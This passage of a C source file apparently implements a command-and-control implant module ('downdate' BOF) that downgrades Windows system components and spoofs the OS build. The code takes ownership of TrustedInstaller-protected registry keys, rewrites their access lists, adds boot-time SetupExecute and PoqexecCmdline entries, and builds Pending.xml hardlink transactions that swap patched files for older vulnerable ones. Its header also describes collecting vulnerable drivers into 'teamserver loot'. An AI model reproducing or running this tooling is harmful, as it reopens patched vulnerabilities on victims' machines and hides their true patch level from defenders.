/*
 * downdate — Windows component downgrade / build spoof / vulnerable binary collector (Maelstrom Coffee BOF)
 *
 * Pure C, no CRT, no windows.h. All Win32 imports via DECLSPEC_IMPORT DLL$Func (audited by tools/bof_audit.py).
 * All output via CALLBACK_OUTPUT (never CALLBACK_ERROR -> session and InlineExecute stay clean).
 *
 * Commands (arg0 int):
 *   0 CMD_INFO     — OS build (registry + RtlGetVersion), admin, VBS, TrustedInstaller start, pending state
 *   1 CMD_STAGE    — build Pending.xml with HardlinkFile entries, backup current files, set CBS/SideBySide
 *                    registry keys. Reboot ONLY when F_REBOOT is set. Suite-coherent WinSxS resolution
 *                    picks ONE oldest shared revision for all src="auto" entries (no mixed-CU kernel sets).
 *   2 CMD_ROLLBACK — stage rollback Pending.xml from backup copies (manifest-driven or explicit dst list)
 *   3 CMD_COLLECT  — copy target drivers/DLLs to local staging dir and report COLLECTED<TAB>path lines
 *                    (Python wrapper then pulls them into teamserver loot via native download)
 *   4 CMD_SPOOF    — set CurrentBuild / CurrentBuildNumber / UBR registry values (or restore with F_RESTORE_VER).
 *                    Cosmetic for winver / registry readers; RtlGetVersion still reports ntoskrnl build.
 */
#include <stdint.h>
#include <stddef.h>

#define DLLIMP __declspec(dllimport)
#define WINAPI __attribute__((stdcall))
#define CALLBACK_OUTPUT 0x0

typedef void *HANDLE;
typedef void *HKEY;
typedef unsigned long DWORD;
typedef unsigned int UINT;
typedef int BOOL;
typedef unsigned char BYTE;
typedef unsigned short WORD;
typedef unsigned short WCHAR;
typedef long LONG;
typedef size_t SIZE_T;
typedef char *LPSTR;
typedef const char *LPCSTR;

typedef struct { DWORD LowPart; LONG HighPart; } LUID, *PLUID;
typedef struct { DWORD PrivilegeCount; struct { LUID Luid; DWORD Attributes; } Privileges[1]; } TOKEN_PRIVILEGES;
typedef struct { DWORD dwLowDateTime; DWORD dwHighDateTime; } FILETIME;
typedef struct {
    DWORD dwFileAttributes;
    FILETIME ftCreationTime, ftLastAccessTime, ftLastWriteTime;
    DWORD nFileSizeHigh, nFileSizeLow, dwReserved0, dwReserved1;
    char cFileName[260];
    char cAlternateFileName[14];
} WIN32_FIND_DATAA;

typedef struct {
    DWORD dwSignature, dwStrucVersion, dwFileVersionMS, dwFileVersionLS;
    DWORD dwProductVersionMS, dwProductVersionLS, dwFileFlagsMask, dwFileFlags;
    DWORD dwFileOS, dwFileType, dwFileSubtype, dwFileDateMS, dwFileDateLS;
} VS_FIXEDFILEINFO;

typedef struct {
    DWORD dwOSVersionInfoSize, dwMajorVersion, dwMinorVersion, dwBuildNumber, dwPlatformId;
    WCHAR szCSDVersion[128];
} OSVERSIONINFOW;

typedef struct {
    DWORD cb; char *lpReserved, *lpDesktop, *lpTitle;
    DWORD dwX, dwY, dwXSize, dwYSize, dwXCountChars, dwYCountChars, dwFillAttribute, dwFlags;
    WORD wShowWindow, cbReserved2; BYTE *lpReserved2;
    HANDLE hStdInput, hStdOutput, hStdError;
} DD_STARTUPINFOA;
typedef struct { HANDLE hProcess, hThread; DWORD dwProcessId, dwThreadId; } DD_PROCESS_INFORMATION;

typedef struct {
    char *original, *buffer;
    int length, size;
} datap;

DLLIMP void BeaconDataParse(datap *p, char *buf, int size);
DLLIMP int BeaconDataInt(datap *p);
DLLIMP int BeaconDataLength(datap *p);
DLLIMP char *BeaconDataExtract(datap *p, int *size);
DLLIMP void BeaconPrintf(int type, const char *fmt, ...);
DLLIMP BOOL BeaconIsAdmin(void);

/* KERNEL32 */
DLLIMP DWORD WINAPI KERNEL32$GetLastError(void);
DLLIMP HANDLE WINAPI KERNEL32$GetProcessHeap(void);
DLLIMP void *WINAPI KERNEL32$HeapAlloc(HANDLE, DWORD, SIZE_T);
DLLIMP BOOL WINAPI KERNEL32$HeapFree(HANDLE, DWORD, void *);
DLLIMP BOOL WINAPI KERNEL32$CloseHandle(HANDLE);
DLLIMP HANDLE WINAPI KERNEL32$CreateFileA(LPCSTR, DWORD, DWORD, void *, DWORD, DWORD, HANDLE);
DLLIMP BOOL WINAPI KERNEL32$WriteFile(HANDLE, const void *, DWORD, DWORD *, void *);
DLLIMP BOOL WINAPI KERNEL32$ReadFile(HANDLE, void *, DWORD, DWORD *, void *);
DLLIMP DWORD WINAPI KERNEL32$GetFileSize(HANDLE, DWORD *);
DLLIMP DWORD WINAPI KERNEL32$SetFilePointer(HANDLE, long, long *, DWORD);
DLLIMP BOOL WINAPI KERNEL32$CopyFileA(LPCSTR, LPCSTR, BOOL);
DLLIMP BOOL WINAPI KERNEL32$CreateDirectoryA(LPCSTR, void *);
DLLIMP BOOL WINAPI KERNEL32$DeleteFileA(LPCSTR);
DLLIMP BOOL WINAPI KERNEL32$RemoveDirectoryA(LPCSTR);
DLLIMP DWORD WINAPI KERNEL32$GetFileAttributesA(LPCSTR);
DLLIMP HANDLE WINAPI KERNEL32$FindFirstFileA(LPCSTR, WIN32_FIND_DATAA *);
DLLIMP BOOL WINAPI KERNEL32$FindNextFileA(HANDLE, WIN32_FIND_DATAA *);
DLLIMP BOOL WINAPI KERNEL32$FindClose(HANDLE);
DLLIMP DWORD WINAPI KERNEL32$ExpandEnvironmentStringsA(LPCSTR, LPSTR, DWORD);
DLLIMP DWORD WINAPI KERNEL32$GetEnvironmentVariableA(LPCSTR, LPSTR, DWORD);
DLLIMP BOOL WINAPI KERNEL32$CreateProcessA(LPCSTR, LPSTR, void *, void *, BOOL, DWORD, void *, LPCSTR, void *, void *);
DLLIMP DWORD WINAPI KERNEL32$WaitForSingleObject(HANDLE, DWORD);
DLLIMP BOOL WINAPI KERNEL32$GetExitCodeProcess(HANDLE, DWORD *);

/* ADVAPI32 */
DLLIMP BOOL WINAPI ADVAPI32$OpenProcessToken(HANDLE, DWORD, HANDLE *);
DLLIMP BOOL WINAPI ADVAPI32$LookupPrivilegeValueA(LPCSTR, LPCSTR, PLUID);
DLLIMP BOOL WINAPI ADVAPI32$AdjustTokenPrivileges(HANDLE, BOOL, TOKEN_PRIVILEGES *, DWORD, void *, DWORD *);
DLLIMP LONG WINAPI ADVAPI32$RegOpenKeyExA(HKEY, LPCSTR, DWORD, DWORD, HKEY *);
DLLIMP LONG WINAPI ADVAPI32$RegCreateKeyExA(HKEY, LPCSTR, DWORD, LPSTR, DWORD, DWORD, void *, HKEY *, DWORD *);
DLLIMP LONG WINAPI ADVAPI32$RegSetValueExA(HKEY, LPCSTR, DWORD, DWORD, const BYTE *, DWORD);
DLLIMP LONG WINAPI ADVAPI32$RegQueryValueExA(HKEY, LPCSTR, DWORD *, DWORD *, BYTE *, DWORD *);
DLLIMP LONG WINAPI ADVAPI32$RegCloseKey(HKEY);
DLLIMP LONG WINAPI ADVAPI32$RegLoadKeyA(HKEY, LPCSTR, LPCSTR);
DLLIMP LONG WINAPI ADVAPI32$RegDeleteKeyA(HKEY, LPCSTR);
DLLIMP LONG WINAPI ADVAPI32$RegDeleteValueA(HKEY, LPCSTR);
DLLIMP LONG WINAPI ADVAPI32$RegSetKeySecurity(HKEY, DWORD, void *);
DLLIMP LONG WINAPI ADVAPI32$RegGetKeySecurity(HKEY, DWORD, void *, DWORD *);
DLLIMP BOOL WINAPI ADVAPI32$ConvertStringSidToSidA(LPCSTR, void **);
DLLIMP void *WINAPI KERNEL32$LocalFree(void *);
DLLIMP BOOL WINAPI ADVAPI32$GetSecurityDescriptorDacl(void *, int *, void **, int *);
DLLIMP BOOL WINAPI ADVAPI32$InitializeAcl(void *, DWORD, DWORD);
DLLIMP BOOL WINAPI ADVAPI32$AddAccessDeniedAce(void *, DWORD, DWORD, void *);
DLLIMP BOOL WINAPI ADVAPI32$AddAce(void *, DWORD, DWORD, void *, DWORD);
DLLIMP BOOL WINAPI ADVAPI32$InitializeSecurityDescriptor(void *, DWORD);
DLLIMP BOOL WINAPI ADVAPI32$SetSecurityDescriptorDacl(void *, int, void *, int);
DLLIMP BOOL WINAPI ADVAPI32$MakeSelfRelativeSD(void *, void *, DWORD *);
DLLIMP DWORD WINAPI ADVAPI32$SetNamedSecurityInfoA(char *, DWORD, DWORD, void *, void *, void *, void *);
DLLIMP BOOL WINAPI ADVAPI32$GetSecurityDescriptorOwner(void *, void **, int *);
DLLIMP BOOL WINAPI ADVAPI32$CreateWellKnownSid(int, void *, void *, DWORD *);
DLLIMP BOOL WINAPI ADVAPI32$GetAce(void *, DWORD, void **);
DLLIMP BOOL WINAPI ADVAPI32$AddAccessAllowedAce(void *, DWORD, DWORD, void *);
DLLIMP BOOL WINAPI ADVAPI32$IsValidAcl(void *);
DLLIMP BOOL WINAPI ADVAPI32$SetSecurityDescriptorOwner(void *, void *, int);
DLLIMP BOOL WINAPI ADVAPI32$StartServiceA(HANDLE, DWORD, const char **);
DLLIMP HANDLE WINAPI ADVAPI32$OpenSCManagerA(LPCSTR, LPCSTR, DWORD);
DLLIMP HANDLE WINAPI ADVAPI32$OpenServiceA(HANDLE, LPCSTR, DWORD);
DLLIMP BOOL WINAPI ADVAPI32$ChangeServiceConfigA(HANDLE, DWORD, DWORD, DWORD, LPCSTR, LPCSTR, DWORD *, LPCSTR, LPCSTR, LPCSTR, LPCSTR);
DLLIMP BOOL WINAPI ADVAPI32$QueryServiceConfigA(HANDLE, void *, DWORD, DWORD *);
DLLIMP BOOL WINAPI ADVAPI32$CloseServiceHandle(HANDLE);
DLLIMP BOOL WINAPI ADVAPI32$ControlService(HANDLE, DWORD, void *);
DLLIMP BOOL WINAPI ADVAPI32$QueryServiceStatus(HANDLE, void *);
DLLIMP void WINAPI KERNEL32$Sleep(DWORD);
DLLIMP BOOL WINAPI ADVAPI32$InitiateSystemShutdownA(LPCSTR, LPSTR, DWORD, BOOL, BOOL);

/* VERSION */
DLLIMP DWORD WINAPI VERSION$GetFileVersionInfoSizeA(LPCSTR, DWORD *);
DLLIMP BOOL WINAPI VERSION$GetFileVersionInfoA(LPCSTR, DWORD, DWORD, void *);
DLLIMP BOOL WINAPI VERSION$VerQueryValueA(const void *, LPCSTR, void **, UINT *);

/* NTDLL */
DLLIMP LONG WINAPI NTDLL$RtlGetVersion(OSVERSIONINFOW *);

#define INVALID_HANDLE_VALUE ((HANDLE)(LONG)(-1))
#define GENERIC_READ    0x80000000u
#define GENERIC_WRITE   0x40000000u
#define OPEN_EXISTING   3u
#define OPEN_ALWAYS     4u
#define CREATE_ALWAYS   2u
#define FILE_ATTRIBUTE_NORMAL 0x80u
#define FILE_ATTRIBUTE_DIRECTORY 0x10u
#define INVALID_FILE_ATTRIBUTES 0xffffffffu

#define HKEY_LOCAL_MACHINE ((HKEY)(uintptr_t)0x80000002u)
#define KEY_READ       0x20019u
#define KEY_SET_VALUE  0x0002u
#define KEY_WRITE      0x20006u
#define REG_SZ         1u
#define REG_EXPAND_SZ  2u
#define REG_BINARY     3u
#define REG_DWORD      4u
#define REG_MULTI_SZ   7u

#define TOKEN_ADJUST_PRIVILEGES 0x20u
#define TOKEN_QUERY 0x08u
#define SE_PRIVILEGE_ENABLED 2u

#define SC_MANAGER_CONNECT 0x0001u
#define SERVICE_CHANGE_CONFIG 0x0002u
#define SERVICE_QUERY_CONFIG 0x0004u
#define SERVICE_NO_CHANGE 0xffffffffu
#define SERVICE_AUTO_START 2u

#define HEAP_ZERO_MEMORY 0x8u

#define PENDING_ID "916ae75edb30da0146730000dc1be027"

#define CMD_INFO     0
#define CMD_STAGE    1
#define CMD_ROLLBACK 2
#define CMD_COLLECT  3
#define CMD_SPOOF    4
#define CMD_LOCKDOWN 5
#define CMD_UNLOCK   6

#define F_REBOOT        1
#define F_DRYRUN        2
#define F_COHERENT      4
#define F_FORCE         8
#define F_NO_TI_START   16
#define F_RESTORE_VER   32
#define F_LK_SOFT       64
#define F_CLEAR_PENDING 128
#define F_LK_STOP       256

#define WRITE_DAC 0x00040000u
#define DELETE_ACCESS 0x00010000u
#define SERVICE_STOP_RIGHT 0x0020u
#define SERVICE_QUERY_STATUS_RIGHT 0x0004u
#define DACL_SEC_INFO 4u

#define MAX_PAIRS 16
#define MAX_COLLECT 64
#define MAX_CANDS 32
#define F_COL_FIND 512
#define F_COL_ALL 1024
#define F_COL_CLEANSTAGE 2048
#define F_COL_LIST 4096

#define uout(...) BeaconPrintf(CALLBACK_OUTPUT, __VA_ARGS__)

typedef struct {
    DWORD ms, ls;
    char path[560];
} Cand;

typedef struct {
    char src[520];
    char dst[520];
    char res[600];
    DWORD sms, sls, dms, dls;
    int has_sver, has_dver, is_auto;
} Pair;

static size_t dd_strlen(const char *s) {
    size_t n = 0;
    if (!s) return 0;
    while (s[n]) n++;
    return n;
}

static void dd_memcpy(void *d, const void *s, size_t n) {
    BYTE *dd = (BYTE *)d;
    const BYTE *ss = (const BYTE *)s;
    for (size_t i = 0; i < n; i++) dd[i] = ss[i];
}

static void dd_memset(void *d, int c, size_t n) {
    BYTE *dd = (BYTE *)d;
    for (size_t i = 0; i < n; i++) dd[i] = (BYTE)c;
}

static int dd_memcmp(const void *a, const void *b, size_t n) {
    const BYTE *x = (const BYTE *)a, *y = (const BYTE *)b;
    for (size_t i = 0; i < n; i++) if (x[i] != y[i]) return (int)x[i] - (int)y[i];
    return 0;
}

static void dd_copy(char *d, const char *s, size_t cap) {
    size_t i = 0;
    if (!cap) return;
    if (!s) { d[0] = 0; return; }
    while (s[i] && i + 1 < cap) { d[i] = s[i]; i++; }
    d[i] = 0;
}

static void dd_append(char *d, const char *s, size_t cap) {
    size_t dl = dd_strlen(d);
    if (dl >= cap) return;
    dd_copy(d + dl, s, cap - dl);
}

static int dd_cmp(const char *a, const char *b) {
    while (*a && *a == *b) { a++; b++; }
    return (unsigned char)*a - (unsigned char)*b;
}

static int dd_icmp(const char *a, const char *b) {
    while (*a && *b) {
        int ca = *a, cb = *b;
        if (ca >= 'A' && ca <= 'Z') ca += 32;
        if (cb >= 'A' && cb <= 'Z') cb += 32;
        if (ca != cb) return ca - cb;
        a++; b++;
    }
    return (unsigned char)*a - (unsigned char)*b;
}

static void ver_str(DWORD ms, DWORD ls, char *buf, size_t cap) {
    unsigned a = (ms >> 16) & 0xffffu, b = ms & 0xffffu, c = (ls >> 16) & 0xffffu, d = ls & 0xffffu;
    char *p = buf;
    unsigned vals[4] = { a, b, c, d };
    for (int i = 0; i < 4; i++) {
        char tmp[8];
        int k = 0;
        unsigned v = vals[i];
        if (v == 0) tmp[k++] = '0';
        while (v > 0 && k < 7) { tmp[k++] = (char)('0' + (v % 10)); v /= 10; }
        while (k > 0 && (size_t)(p - buf) + 1 < cap) *p++ = tmp[--k];
        if (i < 3 && (size_t)(p - buf) + 1 < cap) *p++ = '.';
    }
    *p = 0;
}

static const char *basename_a(const char *p) {
    const char *b = p, *c = p;
    while (*c) { if (*c == '\\') b = c + 1; c++; }
    return b;
}

static void norm_path(const char *in, char *out, size_t cap) {
    char tmp[520];
    tmp[0] = 0;
    if (in) {
        DWORD n = KERNEL32$ExpandEnvironmentStringsA(in, tmp, sizeof(tmp));
        if (n == 0 || n >= sizeof(tmp)) dd_copy(tmp, in, sizeof(tmp));
    }
    for (size_t i = 0; tmp[i]; i++) if (tmp[i] == '/') tmp[i] = '\\';
    dd_copy(out, tmp, cap);
}

static int file_exists(const char *p) {
    DWORD a = KERNEL32$GetFileAttributesA(p);
    return (a != INVALID_FILE_ATTRIBUTES && !(a & FILE_ATTRIBUTE_DIRECTORY)) ? 1 : 0;
}

static int read_file_ver(const char *path, DWORD *ms, DWORD *ls) {
    DWORD dummy = 0;
    DWORD sz = VERSION$GetFileVersionInfoSizeA(path, &dummy);
    if (!sz || sz > (16u << 20)) return 0;
    BYTE *buf = (BYTE *)KERNEL32$HeapAlloc(KERNEL32$GetProcessHeap(), HEAP_ZERO_MEMORY, sz);
    if (!buf) return 0;
    int ok = 0;
    if (VERSION$GetFileVersionInfoA(path, 0, sz, buf)) {
        VS_FIXEDFILEINFO *fi = NULL;
        UINT len = 0;
        if (VERSION$VerQueryValueA(buf, "\\", (void **)&fi, &len) && fi && len >= 16 && fi->dwSignature == 0xFEEF04BDu) {
            *ms = fi->dwFileVersionMS;
            *ls = fi->dwFileVersionLS;
            ok = 1;
        }
    }
    KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, buf);
    return ok;
}

static int enable_priv(const char *name) {
    HANDLE tok = NULL;
    if (!ADVAPI32$OpenProcessToken((HANDLE)(uintptr_t)-1, TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &tok) || !tok)
        return 0;
    TOKEN_PRIVILEGES tp;
    dd_memset(&tp, 0, sizeof(tp));
    tp.PrivilegeCount = 1;
    tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
    int ok = 0;
    if (ADVAPI32$LookupPrivilegeValueA(NULL, name, &tp.Privileges[0].Luid))
        ok = ADVAPI32$AdjustTokenPrivileges(tok, 0, &tp, 0, NULL, NULL) ? 1 : 0;
    KERNEL32$CloseHandle(tok);
    return ok;
}

static int is_vbs_running(void) {
    HKEY h = NULL;
    int vbs = 0;
    if (ADVAPI32$RegOpenKeyExA(HKEY_LOCAL_MACHINE, "SYSTEM\\CurrentControlSet\\Control\\DeviceGuard", 0, KEY_READ, &h) == 0) {
        DWORD val = 0, cb = 4, type = 0;
        if (ADVAPI32$RegQueryValueExA(h, "EnableVirtualizationBasedSecurity", NULL, &type, (BYTE *)&val, &cb) == 0 && val == 1)
            vbs = 1;
        ADVAPI32$RegCloseKey(h);
    }
    return vbs;
}

static int reg_read_dword(HKEY root, const char *sub, const char *name, DWORD *out) {
    HKEY h = NULL;
    if (ADVAPI32$RegOpenKeyExA(root, sub, 0, KEY_READ, &h) != 0) return 0;
    DWORD val = 0, cb = 4, type = 0;
    LONG rc = ADVAPI32$RegQueryValueExA(h, name, NULL, &type, (BYTE *)&val, &cb);
    ADVAPI32$RegCloseKey(h);
    if (rc != 0 || type != REG_DWORD) return 0;
    *out = val;
    return 1;
}

static int reg_read_sz(HKEY root, const char *sub, const char *name, char *buf, DWORD cap) {
    HKEY h = NULL;
    if (ADVAPI32$RegOpenKeyExA(root, sub, 0, KEY_READ, &h) != 0) return 0;
    DWORD cb = cap, type = 0;
    LONG rc = ADVAPI32$RegQueryValueExA(h, name, NULL, &type, (BYTE *)buf, &cb);
    ADVAPI32$RegCloseKey(h);
    if (rc != 0 || cb == 0) { if (cap) buf[0] = 0; return 0; }
    if (cb >= cap) cb = cap - 1;
    buf[cb] = 0;
    return 1;
}

static int reg_write_dword(HKEY root, const char *sub, const char *name, DWORD val) {
    HKEY h = NULL;
    LONG rc = ADVAPI32$RegCreateKeyExA(root, sub, 0, NULL, 0, KEY_WRITE, NULL, &h, NULL);
    if (rc != 0) return 0;
    rc = ADVAPI32$RegSetValueExA(h, name, 0, REG_DWORD, (const BYTE *)&val, 4);
    ADVAPI32$RegCloseKey(h);
    return rc == 0;
}

static int reg_write_sz(HKEY root, const char *sub, const char *name, const char *val) {
    HKEY h = NULL;
    LONG rc = ADVAPI32$RegCreateKeyExA(root, sub, 0, NULL, 0, KEY_WRITE, NULL, &h, NULL);
    if (rc != 0) return 0;
    rc = ADVAPI32$RegSetValueExA(h, name, 0, REG_SZ, (const BYTE *)val, (DWORD)dd_strlen(val) + 1);
    ADVAPI32$RegCloseKey(h);
    return rc == 0;
}

/* SideBySide\Configuration ACL is TrustedInstaller-owned; SYSTEM/Administrators only have ReadKey by default.
 * Temporarily take ownership + grant FullControl DACL to Administrators/SYSTEM, then restore exact original SD. */
static int open_sxs_elevated(HKEY root, const char *sub, DWORD access, HKEY *out_h, BYTE **saved_sd, DWORD *saved_len) {
    *saved_sd = NULL; *saved_len = 0;
    enable_priv("SeTakeOwnershipPrivilege");
    enable_priv("SeRestorePrivilege");
    enable_priv("SeBackupPrivilege");

    if (ADVAPI32$RegOpenKeyExA(root, sub, 0, access, out_h) == 0 && *out_h) return 1;

    /* Backup original self-relative SD (owner + DACL) for exact restoration */
    HKEY hr = NULL;
    DWORD need = 0;
    if (ADVAPI32$RegOpenKeyExA(root, sub, 0, 0x00020000u /* READ_CONTROL */, &hr) == 0) {
        ADVAPI32$RegGetKeySecurity(hr, 1u | 4u, NULL, &need);
        if (need >= 16 && need <= 65536) {
            *saved_sd = (BYTE *)KERNEL32$HeapAlloc(KERNEL32$GetProcessHeap(), HEAP_ZERO_MEMORY, need);
            if (*saved_sd) {
                *saved_len = need;
                if (ADVAPI32$RegGetKeySecurity(hr, 1u | 4u, *saved_sd, saved_len) != 0) {
                    KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, *saved_sd);
                    *saved_sd = NULL; *saved_len = 0;
                }
            }
        }
        ADVAPI32$RegCloseKey(hr);
    }

    void *adminSid = NULL, *sysSid = NULL;
    ADVAPI32$ConvertStringSidToSidA("S-1-5-32-544", &adminSid);
    ADVAPI32$ConvertStringSidToSidA("S-1-5-18", &sysSid);
    char obj[300];
    dd_copy(obj, "MACHINE\\", sizeof(obj));
    dd_append(obj, sub, sizeof(obj));

    if (adminSid) ADVAPI32$SetNamedSecurityInfoA(obj, 4 /* SE_REGISTRY_KEY */, 1u /* OWNER */, adminSid, NULL, NULL, NULL);

    BYTE aclb[256];
    dd_memset(aclb, 0, sizeof(aclb));
    if (ADVAPI32$InitializeAcl(aclb, sizeof(aclb), 2 /* ACL_REVISION */)) {
        if (adminSid) ADVAPI32$AddAccessAllowedAce(aclb, 2, 0x10000000u /* GENERIC_ALL */, adminSid);
        if (sysSid) ADVAPI32$AddAccessAllowedAce(aclb, 2, 0x10000000u, sysSid);
        ADVAPI32$SetNamedSecurityInfoA(obj, 4, 4u /* DACL */, NULL, NULL, aclb, NULL);
    }

    LONG lrc = ADVAPI32$RegOpenKeyExA(root, sub, 0, access | 0x00080000u | 0x00040000u, out_h);
    if (adminSid) KERNEL32$LocalFree(adminSid);
    if (sysSid) KERNEL32$LocalFree(sysSid);
    return (lrc == 0 && *out_h) ? 1 : 0;
}

static void close_sxs_restore(HKEY root, const char *sub, HKEY h, BYTE *saved_sd, DWORD saved_len) {
    (void)root; (void)sub; (void)saved_len;
    enable_priv("SeRestorePrivilege");
    enable_priv("SeTakeOwnershipPrivilege");
    if (h) {
        LONG rc1 = -1;
        if (saved_sd) rc1 = ADVAPI32$RegSetKeySecurity(h, 4u /* DACL only */, saved_sd);
        ADVAPI32$RegCloseKey(h);
        if (saved_sd) {
            void *owner = NULL; int def = 0;
            if (ADVAPI32$GetSecurityDescriptorOwner(saved_sd, &owner, &def) && owner) {
                char obj[320];
                dd_copy(obj, "MACHINE\\", sizeof(obj));
                dd_append(obj, sub, sizeof(obj));
                DWORD rc2 = ADVAPI32$SetNamedSecurityInfoA(obj, 4 /* SE_REGISTRY_KEY */, 1u /* OWNER */, owner, NULL, NULL, NULL);
                if (rc1 != 0 || rc2 != 0) uout("[!] Registry SD restore note: dacl rc=%ld, owner rc=%lu\n", (long)rc1, (unsigned long)rc2);
            }
        }
    }
    if (saved_sd) KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, saved_sd);
}

static int reg_write_multisz(HKEY root, const char *sub, const char *name, const char *val) {
    size_t n = dd_strlen(val);
    DWORD bytes = (DWORD)(n + 2);
    BYTE *w = (BYTE *)KERNEL32$HeapAlloc(KERNEL32$GetProcessHeap(), HEAP_ZERO_MEMORY, bytes);
    if (!w) return 0;
    dd_memcpy(w, val, n);
    w[n] = 0; w[n + 1] = 0;
    HKEY h = NULL;
    LONG rc = ADVAPI32$RegCreateKeyExA(root, sub, 0, NULL, 0, KEY_WRITE, NULL, &h, NULL);
    LONG create_rc = rc;
    if (rc == 0) {
        rc = ADVAPI32$RegSetValueExA(h, name, 0, REG_MULTI_SZ, w, bytes);
        ADVAPI32$RegCloseKey(h);
        if (rc == 0) { KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, w); return 1; }
    }
    /* Fallback: take temporary ownership/FullControl (needed on SideBySide\Configuration under TrustedInstaller ACL) */
    BYTE *saved_sd = NULL; DWORD saved_len = 0;
    int elev = open_sxs_elevated(root, sub, KEY_WRITE, &h, &saved_sd, &saved_len);
    if (elev) {
        rc = ADVAPI32$RegSetValueExA(h, name, 0, REG_MULTI_SZ, w, bytes);
        close_sxs_restore(root, sub, h, saved_sd, saved_len);
    }
    if (rc != 0) uout("[!] reg_write_multisz diag %s: create_rc=%ld set_rc=%ld elev=%d final_rc=%ld\n", sub, create_rc, create_rc == 0 ? rc : rc, elev, rc);
    KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, w);
    return rc == 0;
}

static void ensure_dir(const char *path) {
    char tmp[560];
    dd_copy(tmp, path, sizeof(tmp));
    for (size_t i = 1; tmp[i]; i++) {
        if (tmp[i] == '\\') {
            tmp[i] = 0;
            KERNEL32$CreateDirectoryA(tmp, NULL);
            tmp[i] = '\\';
        }
    }
    KERNEL32$CreateDirectoryA(tmp, NULL);
}

/* Append a native NT command to HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\SetupExecute (REG_MULTI_SZ).
 * smss.exe executes SetupExecute entries in native NT mode early at boot (poqexec is a native image and
 * cannot be launched from Win32 mode). Existing entries are preserved. */
/* Write PoqexecCmdline under HKLM\COMPONENTS\Configuration using an opened parent hive handle
 * (RegCreateKeyEx on "COMPONENTS\..." directly from HKEY_LOCAL_MACHINE can fail with ERROR_INVALID_PARAMETER). */
static int reg_write_components_poq(const char *val) {
    const char *hkey_name = "COMPONENTS";
    HKEY ph = NULL;
    if (ADVAPI32$RegOpenKeyExA(HKEY_LOCAL_MACHINE, hkey_name, 0, KEY_READ | KEY_WRITE, &ph) != 0 || !ph) return 0;
    HKEY h = NULL;
    LONG rc = ADVAPI32$RegCreateKeyExA(ph, "Configuration", 0, NULL, 0, KEY_WRITE, NULL, &h, NULL);
    ADVAPI32$RegCloseKey(ph);
    if (rc != 0 || !h) return 0;
    /* RegSetValueExA expects ANSI MULTI_SZ and converts to UTF-16 itself */
    size_t n = dd_strlen(val);
    DWORD bytes = (DWORD)(n + 2);
    char *w = (char *)KERNEL32$HeapAlloc(KERNEL32$GetProcessHeap(), HEAP_ZERO_MEMORY, bytes);
    if (!w) { ADVAPI32$RegCloseKey(h); return 0; }
    dd_memcpy(w, val, n);
    w[n] = 0; w[n + 1] = 0;
    rc = ADVAPI32$RegSetValueExA(h, "PoqexecCmdline", 0, REG_MULTI_SZ, (const BYTE *)w, bytes);
    KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, w);
    ADVAPI32$RegCloseKey(h);
    return rc == 0 ? 1 : 0;
}

static int reg_add_setup_execute(const char *cmdline) {
    const char *sub = "SYSTEM\\CurrentControlSet\\Control\\Session Manager";
    HKEY h = NULL;
    if (ADVAPI32$RegOpenKeyExA(HKEY_LOCAL_MACHINE, sub, 0, KEY_READ | KEY_WRITE, &h) != 0 || !h) return 0;
    /* RegQueryValueExA / RegSetValueExA exchange ANSI MULTI_SZ (convert UTF-16 on their own). */
    size_t n = dd_strlen(cmdline);
    DWORD alloc_bytes = 32768 + (DWORD)(n + 4);
    char *w = (char *)KERNEL32$HeapAlloc(KERNEL32$GetProcessHeap(), HEAP_ZERO_MEMORY, alloc_bytes);
    if (!w) { ADVAPI32$RegCloseKey(h); return 0; }
    DWORD cb = alloc_bytes - (DWORD)(n + 4);
    DWORD type = 0;
    LONG rc = ADVAPI32$RegQueryValueExA(h, "SetupExecute", NULL, &type, (BYTE *)w, &cb);
    if (rc != 0 || cb < 2 || type != REG_MULTI_SZ) cb = 0;
    size_t used = cb;
    while (used > 0 && w[used - 1] == 0) used--;
    if (used > 0) w[used++] = 0; /* separator after last existing string */
    dd_memcpy(w + used, cmdline, n);
    w[used + n] = 0;
    w[used + n + 1] = 0;
    DWORD bytes = (DWORD)(used + n + 2);
    rc = ADVAPI32$RegSetValueExA(h, "SetupExecute", 0, REG_MULTI_SZ, (const BYTE *)w, bytes);
    ADVAPI32$RegCloseKey(h);
    KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, w);
    return rc == 0 ? 1 : 0;
}

/* Returns 0 on success or Win32 error (GetLastError) on write failure */
static DWORD write_pending_xml(const char *xml_path, Pair *pairs, int npairs) {
    HANDLE hf = KERNEL32$CreateFileA(xml_path, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hf == INVALID_HANDLE_VALUE) return KERNEL32$GetLastError();
    DWORD gle = 0, w = 0;
    const char *head =
        "<?xml version='1.0' encoding='utf-8'?>\r\n"
        "<PendingTransaction Version=\"3.1\" WcpVersion=\"10.0.22621.2567 (WinBuild.160101.0800)\" Identifier=\"" PENDING_ID "\">\r\n"
        "\t<Transactions>\r\n\t</Transactions>\r\n\t<ChangeList>\r\n\t</ChangeList>\r\n"
        "\t<POQ postAction=\"reboot\">\r\n";
    const char *tail =
        "\t</POQ>\r\n\t<POQ>\r\n\t</POQ>\r\n"
        "\t<InstallerQueue Length=\"0x00000000\">\r\n\t</InstallerQueue>\r\n"
        "\t<RollbackInformation>\r\n\t\t<AdminHints>\r\n\t\t</AdminHints>\r\n\t</RollbackInformation>\r\n"
        "</PendingTransaction>\r\n";
    if (!KERNEL32$WriteFile(hf, head, (DWORD)dd_strlen(head), &w, NULL)) gle = KERNEL32$GetLastError();
    for (int i = 0; i < npairs && !gle; i++) {
        const char *p1 = "\t\t<HardlinkFile source=\"\\??\\";
        const char *p2 = "\" destination=\"\\??\\";
        const char *p3 = "\" />\r\n";
        /* write path text (escape & < > if present) */
        KERNEL32$WriteFile(hf, p1, (DWORD)dd_strlen(p1), &w, NULL);
        for (int part = 0; part < 2; part++) {
            if (part == 1) KERNEL32$WriteFile(hf, p2, (DWORD)dd_strlen(p2), &w, NULL);
            const char *s = part == 0 ? pairs[i].res : pairs[i].dst;
